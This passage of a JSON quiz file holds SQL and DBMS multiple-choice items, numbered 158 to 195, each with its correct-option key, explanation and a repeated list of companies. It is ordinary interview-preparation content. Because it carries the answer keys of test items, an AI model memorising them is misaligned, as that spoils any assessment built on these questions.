        "text": "5, 0"
      }
    ],
    "correctOption": "B",
    "explanation": "COUNT(*) counts total rows (5), while COUNT(column) ignores NULLs (counts 10, 20, 30 = 3).",
    "keyTakeaway": "COUNT(*) counts all rows; COUNT(col) ignores NULL values.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q158"
    ]
  },
  {
    "id": 159,
    "topic": "SQL & DBMS",
    "subtopic": "Referential Integrity",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q159): Cascade deletions",
    "question": "Which foreign key action clause automatically deletes referencing child records when a parent record is deleted?",
    "options": [
      {
        "id": "A",
        "text": "ON DELETE SET NULL"
      },
      {
        "id": "B",
        "text": "ON DELETE CASCADE"
      },
      {
        "id": "C",
        "text": "ON DELETE RESTRICT"
      },
      {
        "id": "D",
        "text": "ON DELETE NO ACTION"
      }
    ],
    "correctOption": "B",
    "explanation": "ON DELETE CASCADE propagates parent deletions down to child rows.",
    "keyTakeaway": "ON DELETE CASCADE automatically removes orphan child records.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q159"
    ]
  },
  {
    "id": 160,
    "topic": "SQL & DBMS",
    "subtopic": "Pattern Matching",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q160): Single character wildcard",
    "question": "In SQL LIKE clauses, which wildcard character matches exactly one single character?",
    "options": [
      {
        "id": "A",
        "text": "%"
      },
      {
        "id": "B",
        "text": "_"
      },
      {
        "id": "C",
        "text": "*"
      },
      {
        "id": "D",
        "text": "?"
      }
    ],
    "correctOption": "B",
    "explanation": "In SQL LIKE: '%' matches zero or more characters; '_' matches exactly one single character.",
    "keyTakeaway": "'_' matches exactly one character; '%' matches any number.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q160"
    ]
  },
  {
    "id": 161,
    "topic": "SQL & DBMS",
    "subtopic": "Transaction Commands",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q161): Saving transaction changes",
    "question": "Which command permanently saves all changes made during the current transaction to the database disk?",
    "options": [
      {
        "id": "A",
        "text": "COMMIT"
      },
      {
        "id": "B",
        "text": "ROLLBACK"
      },
      {
        "id": "C",
        "text": "SAVEPOINT"
      },
      {
        "id": "D",
        "text": "CHECKPOINT"
      }
    ],
    "correctOption": "A",
    "explanation": "COMMIT finalizes transaction changes permanently.",
    "keyTakeaway": "COMMIT writes pending changes to persistent storage.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q161"
    ]
  },
  {
    "id": 162,
    "topic": "SQL & DBMS",
    "subtopic": "Transaction Commands",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q162): Undoing transaction changes",
    "question": "Which command undoes changes made in the current uncommitted transaction?",
    "options": [
      {
        "id": "A",
        "text": "TRUNCATE"
      },
      {
        "id": "B",
        "text": "ROLLBACK"
      },
      {
        "id": "C",
        "text": "DROP"
      },
      {
        "id": "D",
        "text": "REVOKE"
      }
    ],
    "correctOption": "B",
    "explanation": "ROLLBACK cancels pending uncommitted updates, restoring the prior state.",
    "keyTakeaway": "ROLLBACK reverts uncommitted changes.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q162"
    ]
  },
  {
    "id": 163,
    "topic": "SQL & DBMS",
    "subtopic": "DDL vs DML",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q163): High speed table truncation",
    "question": "Which SQL command is a DDL statement that removes all rows and resets identity without logging each row deletion?",
    "options": [
      {
        "id": "A",
        "text": "DELETE"
      },
      {
        "id": "B",
        "text": "TRUNCATE"
      },
      {
        "id": "C",
        "text": "DROP"
      },
      {
        "id": "D",
        "text": "ALTER"
      }
    ],
    "correctOption": "B",
    "explanation": "TRUNCATE is a DDL command that deallocates data pages directly, making it faster than row-by-row DELETE.",
    "keyTakeaway": "TRUNCATE is DDL and faster than DML DELETE.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q163"
    ]
  },
  {
    "id": 164,
    "topic": "SQL & DBMS",
    "subtopic": "Sorting",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q164): Default sorting order",
    "question": "By default, the ORDER BY clause in SQL sorts records in which order?",
    "options": [
      {
        "id": "A",
        "text": "Descending (DESC)"
      },
      {
        "id": "B",
        "text": "Ascending (ASC)"
      },
      {
        "id": "C",
        "text": "Insertion order"
      },
      {
        "id": "D",
        "text": "Random"
      }
    ],
    "correctOption": "B",
    "explanation": "ORDER BY defaults to Ascending (ASC) order.",
    "keyTakeaway": "Default ORDER BY sorting is ASC.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q164"
    ]
  },
  {
    "id": 165,
    "topic": "SQL & DBMS",
    "subtopic": "Subqueries",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q165): Subquery evaluated per row",
    "question": "A subquery that references columns from the outer query and must execute once for every candidate row is called a:",
    "options": [
      {
        "id": "A",
        "text": "Nested subquery"
      },
      {
        "id": "B",
        "text": "Correlated subquery"
      },
      {
        "id": "C",
        "text": "Scalar subquery"
      },
      {
        "id": "D",
        "text": "Common table expression"
      }
    ],
    "correctOption": "B",
    "explanation": "A Correlated Subquery references values from the outer query, evaluating row-by-row.",
    "keyTakeaway": "Correlated subqueries depend dynamically on outer query row context.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q165"
    ]
  },
  {
    "id": 166,
    "topic": "SQL & DBMS",
    "subtopic": "Concurrency Anomalies",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q166): Reading uncommitted updates",
    "question": "When a transaction reads data that has been modified by another concurrent transaction but not yet committed, it is called a:",
    "options": [
      {
        "id": "A",
        "text": "Non-repeatable read"
      },
      {
        "id": "B",
        "text": "Dirty read"
      },
      {
        "id": "C",
        "text": "Phantom read"
      },
      {
        "id": "D",
        "text": "Lost update"
      }
    ],
    "correctOption": "B",
    "explanation": "A Dirty Read occurs when a transaction reads uncommitted changes that could later be rolled back.",
    "keyTakeaway": "Dirty read is reading uncommitted data from another concurrent transaction.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q166"
    ]
  },
  {
    "id": 167,
    "topic": "SQL & DBMS",
    "subtopic": "Isolation Levels",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q167): Highest ANSI isolation level",
    "question": "Which transaction isolation level provides the highest degree of isolation, preventing dirty, non-repeatable, and phantom reads?",
    "options": [
      {
        "id": "A",
        "text": "Read Uncommitted"
      },
      {
        "id": "B",
        "text": "Read Committed"
      },
      {
        "id": "C",
        "text": "Repeatable Read"
      },
      {
        "id": "D",
        "text": "Serializable"
      }
    ],
    "correctOption": "D",
    "explanation": "Serializable is the highest isolation level, executing transactions as if they were strictly sequential.",
    "keyTakeaway": "Serializable is the most secure and strictest isolation level.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q167"
    ]
  },
  {
    "id": 168,
    "topic": "SQL & DBMS",
    "subtopic": "Normalization",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q168): Boyce-Codd Normal Form",
    "question": "Which normal form requires that for every non-trivial functional dependency X -> Y, X must be a superkey?",
    "options": [
      {
        "id": "A",
        "text": "2NF"
      },
      {
        "id": "B",
        "text": "3NF"
      },
      {
        "id": "C",
        "text": "BCNF"
      },
      {
        "id": "D",
        "text": "4NF"
      }
    ],
    "correctOption": "C",
    "explanation": "BCNF is a stricter version of 3NF where every determinant X must be a candidate/super key.",
    "keyTakeaway": "In BCNF, every left-hand determinant in functional dependencies is a superkey.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q168"
    ]
  },
  {
    "id": 169,
    "topic": "SQL & DBMS",
    "subtopic": "DDL Statements",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q169): Permanent table deletion",
    "question": "Which SQL command deletes a table along with its schema structure, constraints, and data permanently from the database?",
    "options": [
      {
        "id": "A",
        "text": "DELETE TABLE"
      },
      {
        "id": "B",
        "text": "DROP TABLE"
      },
      {
        "id": "C",
        "text": "TRUNCATE TABLE"
      },
      {
        "id": "D",
        "text": "REMOVE TABLE"
      }
    ],
    "correctOption": "B",
    "explanation": "DROP TABLE deletes both data and the metadata schema definition permanently.",
    "keyTakeaway": "DROP TABLE removes data plus table schema permanently.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q169"
    ]
  },
  {
    "id": 170,
    "topic": "SQL & DBMS",
    "subtopic": "Integrity Constraints",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q170): Validating value range",
    "question": "Which constraint ensures that all values stored in a column satisfy a specific boolean condition (e.g., age >= 18)?",
    "options": [
      {
        "id": "A",
        "text": "DEFAULT"
      },
      {
        "id": "B",
        "text": "CHECK"
      },
      {
        "id": "C",
        "text": "UNIQUE"
      },
      {
        "id": "D",
        "text": "FOREIGN KEY"
      }
    ],
    "correctOption": "B",
    "explanation": "The CHECK constraint validates that values inserted or updated meet a predicate condition.",
    "keyTakeaway": "CHECK constraints validate column values against boolean expressions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q170"
    ]
  },
  {
    "id": 171,
    "topic": "SQL & DBMS",
    "subtopic": "Set Operators",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q171): Union without duplicates",
    "question": "Which SQL set operator combines the result sets of two queries and eliminates duplicate rows?",
    "options": [
      {
        "id": "A",
        "text": "UNION"
      },
      {
        "id": "B",
        "text": "UNION ALL"
      },
      {
        "id": "C",
        "text": "INTERSECT"
      },
      {
        "id": "D",
        "text": "MINUS"
      }
    ],
    "correctOption": "A",
    "explanation": "UNION combines results and removes duplicate rows; UNION ALL keeps duplicates.",
    "keyTakeaway": "UNION removes duplicates; UNION ALL preserves all duplicate rows.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q171"
    ]
  },
  {
    "id": 172,
    "topic": "SQL & DBMS",
    "subtopic": "Set Operators",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q172): Union with duplicates",
    "question": "Which SQL set operator combines two queries while preserving all duplicate rows for maximum performance?",
    "options": [
      {
        "id": "A",
        "text": "UNION"
      },
      {
        "id": "B",
        "text": "UNION ALL"
      },
      {
        "id": "C",
        "text": "EXCEPT"
      },
      {
        "id": "D",
        "text": "MERGE"
      }
    ],
    "correctOption": "B",
    "explanation": "UNION ALL concatenates result sets without performing sorting to eliminate duplicates.",
    "keyTakeaway": "UNION ALL is faster because it does not deduplicate.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q172"
    ]
  },
  {
    "id": 173,
    "topic": "SQL & DBMS",
    "subtopic": "DML Statements",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q173): Adding new rows",
    "question": "Which SQL statement is used to insert new records into a database table?",
    "options": [
      {
        "id": "A",
        "text": "ADD RECORD"
      },
      {
        "id": "B",
        "text": "INSERT INTO"
      },
      {
        "id": "C",
        "text": "UPDATE"
      },
      {
        "id": "D",
        "text": "CREATE ROW"
      }
    ],
    "correctOption": "B",
    "explanation": "INSERT INTO is the standard DML command to add new records.",
    "keyTakeaway": "INSERT INTO adds new records to a table.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q173"
    ]
  },
  {
    "id": 174,
    "topic": "SQL & DBMS",
    "subtopic": "DML Statements",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q174): Modifying existing rows",
    "question": "Which SQL statement is used to modify values in existing rows of a database table?",
    "options": [
      {
        "id": "A",
        "text": "MODIFY"
      },
      {
        "id": "B",
        "text": "ALTER"
      },
      {
        "id": "C",
        "text": "UPDATE"
      },
      {
        "id": "D",
        "text": "CHANGE"
      }
    ],
    "correctOption": "C",
    "explanation": "UPDATE modifies column values for existing rows matching a WHERE clause.",
    "keyTakeaway": "UPDATE modifies data in existing rows.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q174"
    ]
  },
  {
    "id": 175,
    "topic": "SQL & DBMS",
    "subtopic": "DDL Statements",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q175): Schema alterations",
    "question": "Which SQL statement is used to add, delete, or modify columns in an existing table structure?",
    "options": [
      {
        "id": "A",
        "text": "UPDATE TABLE"
      },
      {
        "id": "B",
        "text": "ALTER TABLE"
      },
      {
        "id": "C",
        "text": "MODIFY TABLE"
      },
      {
        "id": "D",
        "text": "CHANGE TABLE"
      }
    ],
    "correctOption": "B",
    "explanation": "ALTER TABLE is a DDL command that modifies the schema structure of an existing table.",
    "keyTakeaway": "ALTER TABLE modifies table schema columns and constraints.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q175"
    ]
  },
  {
    "id": 176,
    "topic": "SQL & DBMS",
    "subtopic": "Foreign Key Quantity",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q176): Multiple foreign keys",
    "question": "Can a single relational table have more than one FOREIGN KEY constraint?",
    "options": [
      {
        "id": "A",
        "text": "No, maximum 1 foreign key is allowed"
      },
      {
        "id": "B",
        "text": "Yes, a table can reference multiple parent tables"
      },
      {
        "id": "C",
        "text": "Only if the table has no primary key"
      },
      {
        "id": "D",
        "text": "Only in NoSQL databases"
      }
    ],
    "correctOption": "B",
    "explanation": "A table can define multiple foreign keys referencing multiple different parent tables.",
    "keyTakeaway": "A table can have multiple Foreign Keys.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q176"
    ]
  },
  {
    "id": 177,
    "topic": "SQL & DBMS",
    "subtopic": "Views",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q177): Definition of SQL View",
    "question": "What is an SQL View?",
    "options": [
      {
        "id": "A",
        "text": "A physical copy of table data stored in RAM"
      },
      {
        "id": "B",
        "text": "A virtual table based on the result set of an SQL statement"
      },
      {
        "id": "C",
        "text": "A database trigger that runs on insert"
      },
      {
        "id": "D",
        "text": "A temporary table created during query compilation"
      }
    ],
    "correctOption": "B",
    "explanation": "A View is a virtual table representing the compiled result of a stored SELECT query.",
    "keyTakeaway": "Views are virtual tables based on stored queries.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q177"
    ]
  },
  {
    "id": 178,
    "topic": "SQL & DBMS",
    "subtopic": "Index Structures",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q178): Index tree architecture",
    "question": "What data structure is most commonly implemented by relational databases for indexing table columns?",
    "options": [
      {
        "id": "A",
        "text": "Binary Search Tree"
      },
      {
        "id": "B",
        "text": "B-Tree / B+ Tree"
      },
      {
        "id": "C",
        "text": "Linked List"
      },
      {
        "id": "D",
        "text": "Heap"
      }
    ],
    "correctOption": "B",
    "explanation": "B-Trees and B+ Trees provide balanced O(log N) lookups, range scans, and insertions for disk blocks.",
    "keyTakeaway": "B+ Trees are the industry standard index structure for relational databases.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q178"
    ]
  },
  {
    "id": 179,
    "topic": "SQL & DBMS",
    "subtopic": "Joins",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q179): Cartesian product",
    "question": "Which type of SQL join produces the Cartesian product of two tables (multiplying rows of both)?",
    "options": [
      {
        "id": "A",
        "text": "INNER JOIN"
      },
      {
        "id": "B",
        "text": "CROSS JOIN"
      },
      {
        "id": "C",
        "text": "NATURAL JOIN"
      },
      {
        "id": "D",
        "text": "SELF JOIN"
      }
    ],
    "correctOption": "B",
    "explanation": "CROSS JOIN returns the Cartesian product of rows from both tables (N * M rows).",
    "keyTakeaway": "CROSS JOIN creates a Cartesian product.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q179"
    ]
  },
  {
    "id": 180,
    "topic": "SQL & DBMS",
    "subtopic": "Aggregates",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q180): Total numeric sum",
    "question": "Which aggregate function calculates the total sum of all non-null values in a numeric column?",
    "options": [
      {
        "id": "A",
        "text": "TOTAL()"
      },
      {
        "id": "B",
        "text": "SUM()"
      },
      {
        "id": "C",
        "text": "ADD()"
      },
      {
        "id": "D",
        "text": "COUNT()"
      }
    ],
    "correctOption": "B",
    "explanation": "SUM() computes the sum of numeric values in a column.",
    "keyTakeaway": "SUM() totals numeric column values.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q180"
    ]
  },
  {
    "id": 181,
    "topic": "SQL & DBMS",
    "subtopic": "Aggregates",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q181): Arithmetic average",
    "question": "Which aggregate function calculates the arithmetic mean of numeric values in a column?",
    "options": [
      {
        "id": "A",
        "text": "MEAN()"
      },
      {
        "id": "B",
        "text": "AVG()"
      },
      {
        "id": "C",
        "text": "AVERAGE()"
      },
      {
        "id": "D",
        "text": "MEDIAN()"
      }
    ],
    "correctOption": "B",
    "explanation": "AVG() computes the average value of a numeric column.",
    "keyTakeaway": "AVG() computes the mathematical mean.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q181"
    ]
  },
  {
    "id": 182,
    "topic": "SQL & DBMS",
    "subtopic": "Aggregates",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q182): Maximum value",
    "question": "Which SQL function identifies the largest value in a column?",
    "options": [
      {
        "id": "A",
        "text": "TOP()"
      },
      {
        "id": "B",
        "text": "MAX()"
      },
      {
        "id": "C",
        "text": "HIGH()"
      },
      {
        "id": "D",
        "text": "UPPER()"
      }
    ],
    "correctOption": "B",
    "explanation": "MAX() returns the maximum value in a column.",
    "keyTakeaway": "MAX() finds the highest value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q182"
    ]
  },
  {
    "id": 183,
    "topic": "SQL & DBMS",
    "subtopic": "Aggregates",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q183): Minimum value",
    "question": "Which SQL function identifies the smallest value in a column?",
    "options": [
      {
        "id": "A",
        "text": "BOTTOM()"
      },
      {
        "id": "B",
        "text": "MIN()"
      },
      {
        "id": "C",
        "text": "LOW()"
      },
      {
        "id": "D",
        "text": "LEAST()"
      }
    ],
    "correctOption": "B",
    "explanation": "MIN() returns the minimum value in a column.",
    "keyTakeaway": "MIN() finds the lowest value.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q183"
    ]
  },
  {
    "id": 184,
    "topic": "SQL & DBMS",
    "subtopic": "Deduplication",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q184): Eliminating duplicate output",
    "question": "Which SQL keyword is placed directly after SELECT to eliminate duplicate rows from the query output?",
    "options": [
      {
        "id": "A",
        "text": "UNIQUE"
      },
      {
        "id": "B",
        "text": "DISTINCT"
      },
      {
        "id": "C",
        "text": "DIFFERENT"
      },
      {
        "id": "D",
        "text": "SINGLE"
      }
    ],
    "correctOption": "B",
    "explanation": "SELECT DISTINCT filters out duplicate rows from the returned result set.",
    "keyTakeaway": "DISTINCT eliminates duplicate rows in SELECT queries.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q184"
    ]
  },
  {
    "id": 185,
    "topic": "SQL & DBMS",
    "subtopic": "Range Filtering",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q185): Inclusive value range",
    "question": "Which operator tests whether an attribute value falls within an inclusive range [low, high]?",
    "options": [
      {
        "id": "A",
        "text": "IN"
      },
      {
        "id": "B",
        "text": "BETWEEN"
      },
      {
        "id": "C",
        "text": "WITHIN"
      },
      {
        "id": "D",
        "text": "RANGE"
      }
    ],
    "correctOption": "B",
    "explanation": "BETWEEN is inclusive: 'val BETWEEN a AND b' is equivalent to 'val >= a AND val <= b'.",
    "keyTakeaway": "BETWEEN is inclusive of both endpoints.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q185"
    ]
  },
  {
    "id": 186,
    "topic": "SQL & DBMS",
    "subtopic": "List Membership",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q186): Matching against value lists",
    "question": "Which SQL operator checks whether a value matches any element in a list of specified constants or a subquery?",
    "options": [
      {
        "id": "A",
        "text": "EXISTS"
      },
      {
        "id": "B",
        "text": "IN"
      },
      {
        "id": "C",
        "text": "LIKE"
      },
      {
        "id": "D",
        "text": "ANY"
      }
    ],
    "correctOption": "B",
    "explanation": "IN tests whether a value matches any member in a given list.",
    "keyTakeaway": "IN tests membership in a set or subquery.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q186"
    ]
  },
  {
    "id": 187,
    "topic": "SQL & DBMS",
    "subtopic": "NULL Checking",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q187): Testing for nullness",
    "question": "How do you correctly check whether a column contains a NULL value in SQL?",
    "options": [
      {
        "id": "A",
        "text": "WHERE col = NULL"
      },
      {
        "id": "B",
        "text": "WHERE col IS NULL"
      },
      {
        "id": "C",
        "text": "WHERE col == NULL"
      },
      {
        "id": "D",
        "text": "WHERE col ISNULL()"
      }
    ],
    "correctOption": "B",
    "explanation": "In SQL three-valued logic, NULL cannot be compared with '='; you must use 'IS NULL'.",
    "keyTakeaway": "Always use 'IS NULL', never '= NULL'.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q187"
    ]
  },
  {
    "id": 188,
    "topic": "SQL & DBMS",
    "subtopic": "Subquery Existence",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q188): Testing subquery rows",
    "question": "Which SQL operator evaluates to TRUE if a subquery returns one or more rows?",
    "options": [
      {
        "id": "A",
        "text": "CONTAINS"
      },
      {
        "id": "B",
        "text": "EXISTS"
      },
      {
        "id": "C",
        "text": "IN"
      },
      {
        "id": "D",
        "text": "ANY"
      }
    ],
    "correctOption": "B",
    "explanation": "EXISTS checks for the existence of rows in a subquery and short-circuits upon the first match.",
    "keyTakeaway": "EXISTS evaluates true if subquery returns at least one row.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q188"
    ]
  },
  {
    "id": 189,
    "topic": "SQL & DBMS",
    "subtopic": "Default Constraints",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q189): Automatic fallback value",
    "question": "Which constraint automatically assigns a predefined value to a column when an INSERT omits it?",
    "options": [
      {
        "id": "A",
        "text": "AUTO"
      },
      {
        "id": "B",
        "text": "DEFAULT"
      },
      {
        "id": "C",
        "text": "FALLBACK"
      },
      {
        "id": "D",
        "text": "STATIC"
      }
    ],
    "correctOption": "B",
    "explanation": "The DEFAULT constraint assigns a fallback value when no value is provided.",
    "keyTakeaway": "DEFAULT provides fallback values on insert.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q189"
    ]
  },
  {
    "id": 190,
    "topic": "SQL & DBMS",
    "subtopic": "Security Permissions",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q190): Granting privileges",
    "question": "Which SQL command grants security access permissions to database users?",
    "options": [
      {
        "id": "A",
        "text": "ALLOW"
      },
      {
        "id": "B",
        "text": "GRANT"
      },
      {
        "id": "C",
        "text": "PERMIT"
      },
      {
        "id": "D",
        "text": "ASSIGN"
      }
    ],
    "correctOption": "B",
    "explanation": "GRANT gives users specific database permissions (SELECT, INSERT, UPDATE).",
    "keyTakeaway": "GRANT is a DCL command assigning permissions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q190"
    ]
  },
  {
    "id": 191,
    "topic": "SQL & DBMS",
    "subtopic": "Security Permissions",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q191): Revoking privileges",
    "question": "Which SQL command removes previously assigned permissions from a database user?",
    "options": [
      {
        "id": "A",
        "text": "DENY"
      },
      {
        "id": "B",
        "text": "REVOKE"
      },
      {
        "id": "C",
        "text": "REMOVE"
      },
      {
        "id": "D",
        "text": "DELETE"
      }
    ],
    "correctOption": "B",
    "explanation": "REVOKE removes permissions previously granted with GRANT.",
    "keyTakeaway": "REVOKE takes back database privileges.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q191"
    ]
  },
  {
    "id": 192,
    "topic": "SQL & DBMS",
    "subtopic": "ACID Durability",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q192): Persistence after commit",
    "question": "Which ACID property guarantees that once a transaction commits, its updates survive power loss or system crashes?",
    "options": [
      {
        "id": "A",
        "text": "Atomicity"
      },
      {
        "id": "B",
        "text": "Consistency"
      },
      {
        "id": "C",
        "text": "Isolation"
      },
      {
        "id": "D",
        "text": "Durability"
      }
    ],
    "correctOption": "D",
    "explanation": "Durability ensures committed data is written to non-volatile storage and survives failure.",
    "keyTakeaway": "Durability guarantees committed data persists through crashes.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q192"
    ]
  },
  {
    "id": 193,
    "topic": "SQL & DBMS",
    "subtopic": "ACID Isolation",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q193): Independent execution",
    "question": "Which ACID property ensures concurrent transactions execute independently without interfering with each other?",
    "options": [
      {
        "id": "A",
        "text": "Atomicity"
      },
      {
        "id": "B",
        "text": "Consistency"
      },
      {
        "id": "C",
        "text": "Isolation"
      },
      {
        "id": "D",
        "text": "Durability"
      }
    ],
    "correctOption": "C",
    "explanation": "Isolation ensures concurrent execution produces the same state as serial execution.",
    "keyTakeaway": "Isolation prevents concurrent transactions from corrupting each other.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q193"
    ]
  },
  {
    "id": 194,
    "topic": "SQL & DBMS",
    "subtopic": "ACID Consistency",
    "difficulty": "Beginner",
    "scenario": "Database Management System Assessment (Q194): Integrity rule preservation",
    "question": "Which ACID property ensures a transaction brings the database from one valid state to another satisfying all schema rules?",
    "options": [
      {
        "id": "A",
        "text": "Atomicity"
      },
      {
        "id": "B",
        "text": "Consistency"
      },
      {
        "id": "C",
        "text": "Isolation"
      },
      {
        "id": "D",
        "text": "Durability"
      }
    ],
    "correctOption": "B",
    "explanation": "Consistency guarantees that all integrity constraints (keys, checks) are maintained.",
    "keyTakeaway": "Consistency preserves all database invariants and constraints.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "sql",
      "dbms",
      "database",
      "q194"
    ]
  },
  {
    "id": 195,
    "topic": "SQL & DBMS",
    "subtopic": "Key Definitions",
    "difficulty": "Intermediate",
    "scenario": "Database Management System Assessment (Q195): Candidate Key definition",
    "question": "A minimal superkey with no redundant attributes capable of uniquely identifying a record is a:",
    "options": [
      {
        "id": "A",
        "text": "Foreign Key"
      },
      {
        "id": "B",
        "text": "Candidate Key"
      },
      {
        "id": "C",
